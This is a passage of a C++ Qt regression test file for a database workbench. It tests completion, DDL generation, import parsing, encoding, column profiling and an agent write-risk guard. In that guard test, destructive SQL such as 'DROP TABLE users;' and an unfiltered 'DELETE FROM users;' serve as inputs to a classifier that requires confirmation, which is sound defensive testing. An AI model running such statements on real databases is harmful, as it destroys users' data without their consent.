        QVERIFY(!SqlEditor::shouldAcceptCompletionOnKey(Qt::Key_Return, Qt::NoModifier, false));

        const QString cteSql = QStringLiteral("WITH order_summary (order_id, ");
        QVERIFY(SqlCompletionController::isInsideCteColumnList(cteSql, cteSql.size()));
        QCOMPARE(SqlCompletionController::normalizeCteColumnInsertText(
                     cteSql, cteSql.size(), QStringLiteral("orders.total_amount"), QStringLiteral("column")),
                 QStringLiteral("total_amount"));

        const QString selectSql = QStringLiteral("WITH cte AS (SELECT ");
        QVERIFY(!SqlCompletionController::isInsideCteColumnList(selectSql, selectSql.size()));
        QCOMPARE(SqlCompletionController::normalizeCteColumnInsertText(
                     selectSql, selectSql.size(), QStringLiteral("orders.total_amount"), QStringLiteral("column")),
                 QStringLiteral("orders.total_amount"));
    }

    // T12 (#16262): MySQL table designer charset/collation normalization & ALTER TABLE DDL
    {
        quesail::TableDefinition before, after;
        before.exists = after.exists = true;
        before.node.kind = after.node.kind = QStringLiteral("table");
        before.node.database = after.node.database = QStringLiteral("app");
        before.node.object = after.node.object = QStringLiteral("users");
        before.engine = after.engine = QStringLiteral("InnoDB");
        before.charset = QStringLiteral("latin1");
        before.collation = QStringLiteral("latin1_swedish_ci");
        quesail::TableColumn col;
        col.originalName = col.name = QStringLiteral("id");
        col.type = QStringLiteral("bigint");
        col.nullable = false;
        col.primaryKey = 1;
        before.columns = {col};
        after.columns = {col};

        after.charset = QStringLiteral("utf8mb4");
        after.collation = QStringLiteral("latin1_swedish_ci");
        quesail::normalizeTableCharsetCollation(after, before.charset);
        QCOMPARE(after.collation, QString());

        const QStringList ddl = quesail::tableChangeSql(
            []{ quesail::ConnectionProfile p; p.driver = quesail::DatabaseKind::MySQL; return p; }(),
            before, after);
        const QString joined = ddl.join(QLatin1Char('\n'));
        QVERIFY(joined.contains(QStringLiteral("utf8mb4")));
        QVERIFY(!joined.contains(QStringLiteral("latin1_swedish_ci")));
    }
}

void WorkbenchRegressionTest::testSprintUFeatures() {
    // U1 (#10563): DataGridModel multi-row Excel/TSV tabular clipboard paste as new rows
    {
        DataGridModel model;
        quesail::DataPageResult page;
        quesail::TableColumn c1, c2;
        c1.name = QStringLiteral("id");
        c1.type = QStringLiteral("INTEGER");
        c1.primaryKey = 1;
        c2.name = QStringLiteral("name");
        c2.type = QStringLiteral("TEXT");
        page.schema.columns = {c1, c2};
        page.editable = true;
        page.canInsertSingleRow = true;
        page.canUpdateSingleRow = true;
        model.setPage(page);

        const auto parsed = DataGridModel::parseTabularClipboardRows(
            QStringLiteral("id\tname\n1\tAlice\r\n2\tBob\n"));
        QCOMPARE(parsed.size(), 3);
        const int inserted = model.pasteRowsAsNew(parsed, true);
        QCOMPARE(inserted, 2);
        QCOMPARE(model.rowCount(), 2);
        QCOMPARE(model.data(model.index(0, 1), Qt::DisplayRole).toString(), QStringLiteral("Alice"));
        QCOMPARE(model.data(model.index(1, 1), Qt::DisplayRole).toString(), QStringLiteral("Bob"));

        const int insertedWithoutHeader = model.pasteRowsAsNew(
            DataGridModel::parseTabularClipboardRows(QStringLiteral("3\t\"Charlie\tJr\"")), false);
        QCOMPARE(insertedWithoutHeader, 1);
        QCOMPARE(model.rowCount(), 3);
        QCOMPARE(model.data(model.index(2, 1), Qt::DisplayRole).toString(), QStringLiteral("Charlie\tJr"));
    }

    // U2 (#13641): Transposed result grid viewer model (fields/types/comments as rows, records as columns)
    {
        ResultModel source;
        quesail::QueryResult res;
        res.columns = {QStringLiteral("id"), QStringLiteral("title")};
        res.columnTypes = {QStringLiteral("INT"), QStringLiteral("VARCHAR(64)")};
        res.rows = {{1, QStringLiteral("First")}, {2, QStringLiteral("Second")}};
        source.setResult(res);
        source.setColumnComments({QStringLiteral("主键"), QStringLiteral("标题")});

        QScopedPointer<QAbstractTableModel> transposed(quesail::ui::createTransposedResultModel(&source));
        QVERIFY(transposed != nullptr);
        QCOMPARE(transposed->rowCount(), 2);
        QCOMPARE(transposed->columnCount(), 5); // 字段, 类型, 注释, 行 1, 行 2
        QCOMPARE(transposed->data(transposed->index(0, 0), Qt::DisplayRole).toString(), QStringLiteral("id"));
        QCOMPARE(transposed->data(transposed->index(1, 1), Qt::DisplayRole).toString(), QStringLiteral("VARCHAR(64)"));
        QCOMPARE(transposed->data(transposed->index(1, 2), Qt::DisplayRole).toString(), QStringLiteral("标题"));
        QCOMPARE(transposed->data(transposed->index(1, 3), Qt::DisplayRole).toString(), QStringLiteral("First"));
        QCOMPARE(transposed->data(transposed->index(1, 4), Qt::DisplayRole).toString(), QStringLiteral("Second"));
    }

    // U3 (#16153): Nacos DataId pinning & pinned-first sorting
    {
        const QString profileId = QStringLiteral("sprint_u_nacos_pin_test_") +
                                  QString::number(QDateTime::currentMSecsSinceEpoch());
        if (quesail::isNacosConfigPinned(profileId, QStringLiteral("public"), QStringLiteral("DEFAULT_GROUP"), QStringLiteral("app.yaml")))
            quesail::togglePinnedNacosConfig(profileId, QStringLiteral("public"), QStringLiteral("DEFAULT_GROUP"), QStringLiteral("app.yaml"));

        QCOMPARE(quesail::nacosPinEntryKey(QStringLiteral(""), QStringLiteral(""), QStringLiteral("app.yaml")),
                 QStringLiteral("public::DEFAULT_GROUP::app.yaml"));
        QVERIFY(quesail::togglePinnedNacosConfig(profileId, QStringLiteral("public"), QStringLiteral("DEFAULT_GROUP"), QStringLiteral("zebra.yaml")));
        QVERIFY(quesail::isNacosConfigPinned(profileId, QStringLiteral("public"), QStringLiteral("DEFAULT_GROUP"), QStringLiteral("zebra.yaml")));

        quesail::CatalogNode a, b;
        a.kind = b.kind = QStringLiteral("nacosConfig");
        a.database = b.database = QStringLiteral("public");
        a.schema = b.schema = QStringLiteral("DEFAULT_GROUP");
        a.name = QStringLiteral("alpha.yaml");
        b.name = QStringLiteral("zebra.yaml");
        QVector<quesail::CatalogNode> nodes{a, b};
        quesail::sortNacosCatalogNodesPinnedFirst(profileId, nodes);
        QCOMPARE(nodes.first().name, QStringLiteral("zebra.yaml"));

        QVERIFY(!quesail::togglePinnedNacosConfig(profileId, QStringLiteral("public"), QStringLiteral("DEFAULT_GROUP"), QStringLiteral("zebra.yaml")));
        QVERIFY(!quesail::isNacosConfigPinned(profileId, QStringLiteral("public"), QStringLiteral("DEFAULT_GROUP"), QStringLiteral("zebra.yaml")));
    }

    // U4 (#13164): Import Wizard persistent full-filename banner formatting & widget binding
    {
        const QString path = QStringLiteral("/tmp/datasets/monthly_settlement_2026_12_final.csv");
        const QString banner = ImportWizardDialog::formatImportSourceBanner(path);
        QVERIFY(banner.contains(QStringLiteral("monthly_settlement_2026_12_final.csv")));
        QVERIFY(banner.contains(path));

        quesail::ConnectionProfile profile;
        profile.id = QStringLiteral("import_banner_conn");
        profile.driver = quesail::DatabaseKind::SQLite;
        profile.database = QStringLiteral(":memory:");
        quesail::CatalogNode node;
        node.kind = QStringLiteral("table");
        node.database = QStringLiteral("main");
        node.object = QStringLiteral("items");
        quesail::TableDefinition tableDef;
        tableDef.node = node;
        quesail::TableColumn idCol;
        idCol.name = QStringLiteral("id");
        idCol.type = QStringLiteral("INTEGER");
        tableDef.columns = {idCol};
        ImportWizardDialog dlg(profile, node, tableDef);
        auto *bannerLabel = dlg.findChild<QLabel *>(QStringLiteral("importGlobalSourceBanner"));
        QVERIFY(bannerLabel != nullptr);
        QVERIFY(!bannerLabel->text().isEmpty());
    }

    // U5 (#10276): MCP high-risk SQL write classifier + confirmation guard
    {
        const auto dropRisk = quesail::assessAgentSqlWriteRisk(quesail::DatabaseKind::MySQL, QStringLiteral("DROP TABLE users;"));
        QCOMPARE(dropRisk.level, quesail::AgentSqlWriteRisk::HighRiskWrite);
        QVERIFY(dropRisk.requiresConfirmation);

        const auto unfilteredDel = quesail::assessAgentSqlWriteRisk(quesail::DatabaseKind::MySQL, QStringLiteral("DELETE FROM users;"));
        QCOMPARE(unfilteredDel.level, quesail::AgentSqlWriteRisk::HighRiskWrite);
        QVERIFY(unfilteredDel.requiresConfirmation);

        const auto filteredDel = quesail::assessAgentSqlWriteRisk(quesail::DatabaseKind::MySQL, QStringLiteral("DELETE FROM users WHERE id = 7;"));
        QCOMPARE(filteredDel.level, quesail::AgentSqlWriteRisk::LowWrite);
        QVERIFY(!filteredDel.requiresConfirmation);

        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString workspace = dir.filePath(QStringLiteral("store.sqlite"));
        const QString targetDbPath = dir.filePath(QStringLiteral("target.sqlite"));
        {
            QFile dbFile(targetDbPath);
            QVERIFY(dbFile.open(QIODevice::WriteOnly));
            dbFile.close();
        }
        quesail::ConnectionProfile profile;
        profile.id = QStringLiteral("mcp_confirm_sqlite");
        profile.name = QStringLiteral("MCP Confirm Test");
        profile.driver = quesail::DatabaseKind::SQLite;
        profile.database = targetDbPath;
        quesail::ProfileStore(workspace).save({profile});

        QJsonObject policy = quesail::loadAgentPolicy(workspace);
        quesail::setAgentPermission(policy, profile, quesail::AgentPermission::FullAccess);
        quesail::setAgentRequireWriteConfirmation(policy, true);
        quesail::saveAgentPolicy(workspace, policy);
        QVERIFY(quesail::agentRequireWriteConfirmation(quesail::loadAgentPolicy(workspace)));

        const auto blocked = quesail::runAgentTool(
            workspace, QStringLiteral("quesail_execute"),
            {{"connection", profile.id}, {"sql", QStringLiteral("CREATE TABLE t1(id INT); DROP TABLE t1;")}});
        QCOMPARE(blocked.code, QStringLiteral("CONFIRMATION_REQUIRED"));

        const auto confirmed = quesail::runAgentTool(
            workspace, QStringLiteral("quesail_execute"),
            {{"connection", profile.id},
             {"sql", QStringLiteral("CREATE TABLE t1(id INT); INSERT INTO t1 VALUES (1); DROP TABLE t1;")},
             {"confirmed", true}});
        QVERIFY2(confirmed, qPrintable(confirmed.message));
    }

    // U6 (#11043): Recursive SQL file include expansion (SOURCE / \i / @) & cycle/depth guards
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QDir root(dir.path());
        QVERIFY(root.mkpath(QStringLiteral("sub")));

        auto writeFile = [](const QString &path, const QString &text) {
            QFile f(path);
            QVERIFY(f.open(QIODevice::WriteOnly | QIODevice::Text));
            f.write(text.toUtf8());
        };
        writeFile(root.filePath(QStringLiteral("leaf.sql")), QStringLiteral("INSERT INTO items VALUES (1);\n"));
        writeFile(root.filePath(QStringLiteral("sub/child.sql")),
                  QStringLiteral("\\ir ../leaf.sql\nINSERT INTO items VALUES (2);\n"));
        writeFile(root.filePath(QStringLiteral("main.sql")),
                  QStringLiteral("SOURCE sub/child.sql;\n@leaf.sql\nSELECT 1;\n"));

        const auto expanded = quesail::expandSqlFileIncludes(root.filePath(QStringLiteral("main.sql")));
        QVERIFY(expanded.sql.contains(QStringLiteral("INSERT INTO items VALUES (1);")));
        QVERIFY(expanded.sql.contains(QStringLiteral("INSERT INTO items VALUES (2);")));
        QCOMPARE(expanded.includedFiles.size(), 2);

        writeFile(root.filePath(QStringLiteral("cyc_a.sql")), QStringLiteral("SOURCE cyc_b.sql;\n"));
        writeFile(root.filePath(QStringLiteral("cyc_b.sql")), QStringLiteral("\\i cyc_a.sql\n"));
        bool threwCycle = false;
        try {
            quesail::expandSqlFileIncludes(root.filePath(QStringLiteral("cyc_a.sql")));
        } catch (const std::exception &) {
            threwCycle = true;
        }
        QVERIFY(threwCycle);
    }
}

void WorkbenchRegressionTest::testSprintUBugFixesAndRegressions() {
    // U7 (#15391): Vastbase / PostgreSQL GB18030 & GBK encoding normalization + codec roundtrip
    {
        QCOMPARE(quesail::normalizePostgresClientEncoding(QStringLiteral("utf8mb4")), QStringLiteral("UTF8"));
        QCOMPARE(quesail::normalizePostgresClientEncoding(QStringLiteral("cp936")), QStringLiteral("GBK"));
        QCOMPARE(quesail::normalizePostgresClientEncoding(QStringLiteral("gb18030")), QStringLiteral("GB18030"));
        QCOMPARE(quesail::normalizePostgresClientEncoding(QStringLiteral("gb2312")), QStringLiteral("EUC_CN"));

        const QString sample = QStringLiteral("测试Vastbase中文编码");
        const QByteArray encodedGb18030 = quesail::encodeClientText(QStringLiteral("GB18030"), sample);
        QCOMPARE(quesail::decodeClientText(QStringLiteral("GB18030"), encodedGb18030), sample);
        const QByteArray encodedGbk = quesail::encodeClientText(QStringLiteral("GBK"), QStringLiteral("中文GBK"));
        QCOMPARE(quesail::decodeClientText(QStringLiteral("GBK"), encodedGbk), QStringLiteral("中文GBK"));
    }

    // U8 (#15483): Oracle long-running anonymous block timeout 0 / overflow handling
    {
        QCOMPARE(quesail::effectiveOracleCallTimeoutMs(0), quint32(0));
        QCOMPARE(quesail::effectiveOracleCallTimeoutMs(-10), quint32(0));
        QCOMPARE(quesail::effectiveOracleCallTimeoutMs(120), quint32(120000));
        QCOMPARE(quesail::effectiveOracleCallTimeoutMs(5000000), std::numeric_limits<quint32>::max());
    }

    // U9 (#16605): macOS .local mDNS hostname short-TTL DNS cache
    {
        QVERIFY(quesail::isMdnsLocalHostname(QStringLiteral("pg-dev.local")));
        QVERIFY(quesail::isMdnsLocalHostname(QStringLiteral("MacStudio.LOCAL.")));
        QVERIFY(!quesail::isMdnsLocalHostname(QStringLiteral("db.example.com")));
        QVERIFY(!quesail::isMdnsLocalHostname(QStringLiteral(".local")));

        quesail::invalidateCachedHostAddress();
        QCOMPARE(quesail::cachedHostAddressLookup(QStringLiteral("127.0.0.1")), QStringList{QStringLiteral("127.0.0.1")});

        quesail::seedCachedHostAddressForTest(QStringLiteral("nas-db.local"),
                                              QStringList{QStringLiteral("192.168.10.25")}, 30000);
        QCOMPARE(quesail::cachedHostAddressLookup(QStringLiteral("NAS-DB.local.")),
                 QStringList{QStringLiteral("192.168.10.25")});

        quesail::seedCachedHostAddressForTest(QStringLiteral("expired-host.invalid"),
                                              QStringList{QStringLiteral("10.0.0.9")}, 0);
        QVERIFY(!quesail::cachedHostAddressLookup(QStringLiteral("expired-host.invalid"))
                     .contains(QStringLiteral("10.0.0.9")));
        quesail::invalidateCachedHostAddress(QStringLiteral("nas-db.local"));
    }

    // U10 (#15064): Deeply nested SQL anti-freeze guard in editor live diagnostics
    {
        QString deepSql = QStringLiteral("SELECT ");
        for (int i = 0; i < 60; ++i)
            deepSql += QLatin1Char('(');
        deepSql += QStringLiteral("1");
        for (int i = 0; i < 60; ++i)
            deepSql += QLatin1Char(')');
        QVERIFY(SqlDiagnosticController::computeMaxSqlParenNestingDepth(deepSql) >= 60);

        const QString stringParens = QStringLiteral("SELECT '") + QString(70, QLatin1Char('(')) + QStringLiteral("'");
        QCOMPARE(SqlDiagnosticController::computeMaxSqlParenNestingDepth(stringParens), 0);

        const auto cancel = std::make_shared<std::atomic_bool>(false);
        const auto res = checkEditorSql(deepSql, quesail::DatabaseKind::MySQL, QStringLiteral("app"), QStringLiteral("app"), cancel);
        QVERIFY(res.status.contains(QString::number(SqlDiagnosticController::maxLiveDiagnosticNestingDepth)));
        QVERIFY(res.diagnostics.isEmpty());
    }

    // U11 (#14137): MySQL partitioned table DDL preservation & fallback clause builder
    {
        const QString rawDdl = QStringLiteral(
            "CREATE TABLE `events` (\n"
            "  `id` bigint NOT NULL,\n"
            "  `created_at` int NOT NULL\n"
            ") ENGINE=InnoDB\n"
            "/*!50100 PARTITION BY RANGE (`created_at`)\n"
            "(PARTITION p2025 VALUES LESS THAN (2026),\n"
            " PARTITION pmax VALUES LESS THAN MAXVALUE) */;");
        const QString extracted = quesail::extractMySqlPartitionClause(rawDdl);
        QVERIFY(extracted.startsWith(QStringLiteral("PARTITION BY RANGE"), Qt::CaseInsensitive));
        QVERIFY(!extracted.contains(QStringLiteral("/*!50100")));
        QVERIFY(!extracted.endsWith(QStringLiteral("*/")));

        const QString strippedDdl = QStringLiteral(
            "CREATE TABLE `events` (\n  `id` bigint NOT NULL\n) ENGINE=InnoDB;");
        const QString merged = quesail::ensureMySqlPartitionClauseInDdl(strippedDdl, rawDdl, {});
        QVERIFY(merged.contains(QStringLiteral("PARTITION BY RANGE")));
        QVERIFY(merged.endsWith(QLatin1Char(';')));

        quesail::TablePartitionInfo p1, p2;
        p1.name = QStringLiteral("p0");
        p1.partitioningType = QStringLiteral("RANGE");
        p1.highValue = QStringLiteral("1000");
        p2.name = QStringLiteral("pmax");
        p2.partitioningType = QStringLiteral("RANGE");
        p2.highValue = QStringLiteral("MAXVALUE");
        const QString fallback = quesail::buildMySqlPartitionClauseFallback({p1, p2}, QStringLiteral("`id`"));
        QVERIFY(fallback.contains(QStringLiteral("PARTITION BY RANGE (`id`)")));
        QVERIFY(fallback.contains(QStringLiteral("VALUES LESS THAN (1000)")));
        QVERIFY(fallback.contains(QStringLiteral("VALUES LESS THAN MAXVALUE")));
    }

    // U12 (#15815): Workspace top tab bar quick filter box & tab matching
    {
        QVERIFY(quesail::ui::WorkspaceTabs::matchesTabFilter(QStringLiteral("prod · orders_report"), QStringLiteral("orders")));
        QVERIFY(quesail::ui::WorkspaceTabs::matchesTabFilter(QStringLiteral("prod · orders_report"), QStringLiteral("prod report")));
        QVERIFY(!quesail::ui::WorkspaceTabs::matchesTabFilter(QStringLiteral("prod · orders_report"), QStringLiteral("billing")));

        quesail::ui::WorkspaceTabs tabs;
        tabs.resize(800, 300);
        tabs.insertWorkspace(new QWidget, QIcon(), QStringLiteral("query_alpha"));
        tabs.insertWorkspace(new QWidget, QIcon(), QStringLiteral("orders_daily"));
        tabs.insertWorkspace(new QWidget, QIcon(), QStringLiteral("orders_monthly"));

        tabs.setTabFilterText(QStringLiteral("orders"));
        QCOMPARE(tabs.tabFilterText(), QStringLiteral("orders"));
        QVERIFY(!tabs.isTabVisible(0));
        QVERIFY(tabs.isTabVisible(1));
        QVERIFY(tabs.isTabVisible(2));

        tabs.setTabFilterText(QString());
        QVERIFY(tabs.isTabVisible(0));
        QVERIFY(tabs.isTabVisible(1));
        QVERIFY(tabs.isTabVisible(2));
    }
}

void WorkbenchRegressionTest::testSprintVFeatures() {
    // V1 (dbeaver#4250 + dbeaver#5693): Data dictionary Markdown/HTML + batch multi-object DDL export
    {
        quesail::TableDefinition t1;
        t1.node.kind = QStringLiteral("table");
        t1.node.schema = QStringLiteral("sales");
        t1.node.object = QStringLiteral("orders");
        t1.engine = QStringLiteral("InnoDB");
        t1.comment = QStringLiteral("订单主表 | 核心");
        quesail::TableColumn c1, c2;
        c1.name = QStringLiteral("id");
        c1.type = QStringLiteral("bigint");
        c1.nullable = false;
        c1.primaryKey = 1;
        c1.autoIncrement = true;
        c1.comment = QStringLiteral("主键");
        c2.name = QStringLiteral("status");
        c2.type = QStringLiteral("varchar(32)");
        c2.defaultExpression = QStringLiteral("'NEW'");
        c2.comment = QStringLiteral("状态 | 枚举");
        t1.columns = {c1, c2};

        const QString md = quesail::formatDataDictionaryMarkdown({t1}, QStringLiteral("交易域数据字典"));
        QVERIFY(md.contains(QStringLiteral("# 交易域数据字典")));
        QVERIFY(md.contains(QStringLiteral("sales.orders")));
        QVERIFY(md.contains(QStringLiteral("订单主表 \\| 核心")));
        QVERIFY(md.contains(QStringLiteral("状态 \\| 枚举")));

        const QString html = quesail::formatDataDictionaryHtml({t1}, QStringLiteral("Dict <v1>"));
        QVERIFY(html.contains(QStringLiteral("&lt;v1&gt;")));
        QVERIFY(html.contains(QStringLiteral("sales.orders")));

        const QString batch = quesail::formatBatchObjectsDdl(
            {{QStringLiteral("orders"), QStringLiteral("CREATE TABLE orders(id INT)")},
             {QStringLiteral("items"), QStringLiteral("CREATE TABLE items(id INT);")}},
            true);
        QVERIFY(batch.contains(QStringLiteral("-- Object: orders")));
        QVERIFY(batch.contains(QStringLiteral("CREATE TABLE orders(id INT);")));
        QVERIFY(batch.contains(QStringLiteral("-- Object: items")));
    }

    // V2 (dbeaver#17817): SqlEditor Ctrl/Cmd+Wheel font zoom & Ctrl/Cmd+0 reset
    {
        SqlEditor editor;
        editor.applyPreferences(12, 4, false, true, 1, 150, 1.0);
        QCOMPARE(editor.currentFontPointSize(), 12);
        QCOMPARE(editor.zoomFontBySteps(2), 14);
        QCOMPARE(editor.currentFontPointSize(), 14);
        QCOMPARE(editor.zoomFontBySteps(100), 32);
        QCOMPARE(editor.zoomFontBySteps(-100), 8);
        editor.resetFontZoom();
        QCOMPARE(editor.currentFontPointSize(), 12);
    }

    // V3 & V7 (beekeeper#1679 + pgadmin4#7890): defaultQueryRunCurrent & confirmBeforeExit persistence + QueryPane wiring
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString settingsPath = dir.filePath(QStringLiteral("app.json"));
        ApplicationSettings saved;
        saved.defaultQueryRunCurrent = true;
        saved.confirmBeforeExit = true;
        saveApplicationSettings(settingsPath, saved);

        const ApplicationSettings loaded = loadApplicationSettings(settingsPath);
        QVERIFY(loaded.defaultQueryRunCurrent);
        QVERIFY(loaded.confirmBeforeExit);

        quesail::ConnectionProfile sqlite;
        sqlite.id = QStringLiteral("v3_sqlite");
        sqlite.driver = quesail::DatabaseKind::SQLite;
        QueryPane qp({sqlite}, quesail::WorkspaceTabKind::Query);
        QVERIFY(!qp.defaultQueryRunCurrent());
        qp.setDefaultQueryRunCurrent(true);
        QVERIFY(qp.defaultQueryRunCurrent());
    }

    // V4 (Sequel-Ace#1622): Remember last result export format filter
    {
        const QString available = QStringLiteral("CSV (*.csv);;JSON (*.json);;Excel (*.xlsx);;Markdown (*.md)");
        quesail::ui::saveLastResultExportFilter(QStringLiteral("Markdown (*.md)"));
        QCOMPARE(quesail::ui::loadLastResultExportFilter(available), QStringLiteral("Markdown (*.md)"));
        QCOMPARE(quesail::ui::loadLastResultExportFilter(QStringLiteral("CSV (*.csv);;JSON (*.json)")),
                 QStringLiteral("CSV (*.csv)"));
    }

    // V5 (Sequel-Ace#290): DataPane "View Current SQL" preview SQL generation
    {
        quesail::ConnectionProfile sqlite;
        sqlite.id = QStringLiteral("v5_sql");
        sqlite.driver = quesail::DatabaseKind::SQLite;
        quesail::CatalogNode tbl;
        tbl.kind = QStringLiteral("table");
        tbl.database = QStringLiteral("main");
        tbl.name = tbl.object = QStringLiteral("invoices");
        quesail::QueryService service;
        DataPane pane(sqlite, tbl, service, [sqlite] { return sqlite; });

        quesail::DataPageResult page;
        quesail::TableColumn c1, c2;
        c1.name = QStringLiteral("id");
        c1.type = QStringLiteral("INTEGER");
        c1.primaryKey = 1;
        c2.name = QStringLiteral("customer");
        c2.type = QStringLiteral("TEXT");
        page.schema.exists = true;
        page.schema.node = tbl;
        page.schema.columns = {c1, c2};
        page.result.columns = {QStringLiteral("id"), QStringLiteral("customer")};
        page.request.pageSize = 250;
        pane.acceptPage(page);
        pane.linkColumnToFilterBar(1, QStringLiteral("Acme"));
        const QString previewSql = pane.buildPreviewSelectSql();
        QVERIFY(previewSql.contains(QStringLiteral("SELECT")));
        QVERIFY(previewSql.contains(QStringLiteral("invoices")));
        QVERIFY(previewSql.contains(QStringLiteral("LIMIT 250")));
    }

    // V6 (TablePlus#2791): Multi-CSV batch selection banner formatting
    {
        QCOMPARE(ImportWizardDialog::formatImportBatchBanner({}),
                 QStringLiteral("当前数据源：尚未选择导入文件"));
        const QString multi = ImportWizardDialog::formatImportBatchBanner(
            {QStringLiteral("/tmp/part_01.csv"), QStringLiteral("/tmp/part_02.csv"), QStringLiteral("/tmp/part_03.csv")});
        QVERIFY(multi.contains(QStringLiteral("3")));
        QVERIFY(multi.contains(QStringLiteral("part_01.csv")));
    }
}

void WorkbenchRegressionTest::testSprintVBugFixesAndRegressions() {
    // V8 (primary-mirror#8097): Column fill rate, null rate, distinct cardinality, median & top values
    {
        quesail::QueryResult res;
        res.columns = {QStringLiteral("amount"), QStringLiteral("region")};
        res.rows = {
            {10, QStringLiteral("east")},
            {QVariant{}, QStringLiteral("west")},
            {30, QStringLiteral("east")},
            {20, QStringLiteral("north")},
            {40, QVariant{}},
        };

        const auto prof = quesail::computeColumnProfile(res, 0, 3);
        QCOMPARE(prof.columnName, QStringLiteral("amount"));
        QCOMPARE(prof.totalRows, qint64(5));
        QCOMPARE(prof.nonNullCount, qint64(4));
        QCOMPARE(prof.nullCount, qint64(1));
        QVERIFY(std::abs(prof.fillRatePercent - 80.0) < 1e-6);
        QVERIFY(std::abs(prof.nullRatePercent - 20.0) < 1e-6);
        QCOMPARE(prof.distinctCount, qint64(4));
        QVERIFY(prof.hasNumeric);
        QCOMPARE(prof.numericCount, qint64(4));
        QVERIFY(std::abs(prof.sum - 100.0) < 1e-6);
        QVERIFY(std::abs(prof.average - 25.0) < 1e-6);
        QVERIFY(std::abs(prof.median - 25.0) < 1e-6);

        const auto reg = quesail::computeColumnProfile(res, 1, 2);
        QCOMPARE(reg.topValues.size(), 2);
        QCOMPARE(reg.topValues.first().displayValue, QStringLiteral("east"));
        QCOMPARE(reg.topValues.first().count, qint64(2));
    }

    // V9 (primary-mirror#17013): HTTP self-signed TLS verify mode & 308 redirect diagnostic
    {
        QCOMPARE(quesail::native::HttpJsonTransport::effectiveHttpPeerVerifyMode(quesail::SslVerification::Encryption),
                 QSslSocket::VerifyNone);
        QCOMPARE(quesail::native::HttpJsonTransport::effectiveHttpPeerVerifyMode(quesail::SslVerification::CertificateAuthority),
                 QSslSocket::VerifyPeer);
        QCOMPARE(quesail::native::HttpJsonTransport::effectiveHttpPeerVerifyMode(quesail::SslVerification::Identity),
                 QSslSocket::VerifyPeer);

        quesail::ConnectionProfile es;
        es.driver = quesail::DatabaseKind::Elasticsearch;
        es.host = QStringLiteral("127.0.0.1");
        es.port = 9200;
        es.tls = true;
        es.ssl.verification = quesail::SslVerification::Encryption;
        quesail::native::HttpJsonTransport transport(es);
        QVERIFY(!transport.verifiesPeer());

        const QString err = quesail::native::HttpJsonTransport::formatHttpRedirectError(
            308, QByteArrayLiteral("https://es-internal:9200/"));
        QVERIFY(err.contains(QStringLiteral("308")));
        QVERIFY(err.contains(QStringLiteral("https://es-internal:9200/")));
    }

    // V10 (HeidiSQL#2683 + dbeaver#34071): BINARY(16) UUID literal & multi-target database script execution
    {
        const QString uuidStr = QStringLiteral("550e8400-e29b-41d4-a716-446655440000");
        QCOMPARE(quesail::formatBinaryUuidWhereLiteral(uuidStr, QStringLiteral("BINARY(16)"), quesail::DatabaseKind::MySQL),
                 QStringLiteral("X'550E8400E29B41D4A716446655440000'"));
        QCOMPARE(quesail::formatBinaryUuidWhereLiteral(uuidStr, QStringLiteral("BYTEA"), quesail::DatabaseKind::PostgreSQL),
                 QStringLiteral("'\\x550e8400e29b41d4a716446655440000'::bytea"));
        QCOMPARE(quesail::formatBinaryUuidWhereLiteral(uuidStr, QStringLiteral("BINARY(16)"), quesail::DatabaseKind::SQLServer),
                 QStringLiteral("0x550E8400E29B41D4A716446655440000"));

        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString dbA = dir.filePath(QStringLiteral("db_a.sqlite"));
        const QString dbB = dir.filePath(QStringLiteral("db_b.sqlite"));
        for (const QString &p : {dbA, dbB}) {
            QFile f(p);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.close();
        }
        quesail::ConnectionProfile base;
        base.id = QStringLiteral("v10_multi");
        base.driver = quesail::DatabaseKind::SQLite;
        quesail::MultiTargetScriptTask task;
        task.sql = QStringLiteral("CREATE TABLE t(id INTEGER PRIMARY KEY); INSERT INTO t VALUES (42);");
        task.targetDatabases = {dbA, dbB};
        task.transaction = true;
        const auto report = quesail::executeMultiTargetSqlScript(base, task, {quesail::cancellation(), {}});
        QCOMPARE(report.totalTargets, 2);
        QCOMPARE(report.succeededTargets, 2);
        QCOMPARE(report.failedTargets, 0);
        QVERIFY(!report.cancelled);
        QCOMPARE(report.outcomes.size(), 2);
        QCOMPARE(report.outcomes.at(0).statementsSucceeded, 2);
        QCOMPARE(report.outcomes.at(1).statementsSucceeded, 2);
    }
}

void WorkbenchRegressionTest::testSprintWFeatures() {
    // W1 (dbeaver#4979): ZLIB compressed BLOB detection & bounded inflate preview
    {
        const QByteArray payload = QByteArrayLiteral("{\"service\":\"orders\",\"count\":42,\"status\":\"ok\"}");
        const QByteArray zlibStream = qCompress(payload).mid(4);
        const auto decompressed = quesail::decompressBlobPayload(zlibStream, 4096);
        QVERIFY(decompressed.decompressed);
        QCOMPARE(decompressed.algorithm, QStringLiteral("ZLIB"));
        QCOMPARE(decompressed.data, payload);

        const auto inspected = quesail::inspectCellValue(zlibStream, QStringLiteral("BLOB"));
        QCOMPARE(inspected.kind, quesail::CellContentKind::Json);
        QVERIFY(inspected.extraMeta.contains(QStringLiteral("ZLIB")));
        QVERIFY(inspected.formattedText.contains(QStringLiteral("\"service\"")));
    }

    // W2 & W3 (dbeaver#35020 + TablePlus#1523): Quoted empty string vs unquoted NULL + European comma decimals
    {
        const auto cells = ImportWizardDialog::parseCsvLineWithQuotes(
            QStringLiteral("1,\"\",,\"1.234,56\",NULL"), QLatin1Char(','));
        QCOMPARE(cells.size(), 5);
        QVERIFY(!cells.at(0).quoted);
        QVERIFY(cells.at(1).quoted);
        QCOMPARE(ImportWizardDialog::resolveImportedCellValue(cells.at(1), true, false).toString(), QStringLiteral(""));
        QVERIFY(!cells.at(2).quoted);
        QVERIFY(ImportWizardDialog::resolveImportedCellValue(cells.at(2), true, false).isNull());
        QVERIFY(ImportWizardDialog::resolveImportedCellValue(cells.at(4), true, false).isNull());

        QCOMPARE(ImportWizardDialog::normalizeEuropeanDecimal(
                     QStringLiteral("1.234,56"), QStringLiteral("DECIMAL(10,2)"), true).toString(),
                 QStringLiteral("1234.56"));
        QCOMPARE(ImportWizardDialog::normalizeEuropeanDecimal(
                     QStringLiteral("-12,5"), QStringLiteral("DOUBLE"), true).toString(),
                 QStringLiteral("-12.5"));
        QCOMPARE(ImportWizardDialog::normalizeEuropeanDecimal(
                     QStringLiteral("12,34"), QStringLiteral("VARCHAR(32)"), true).toString(),
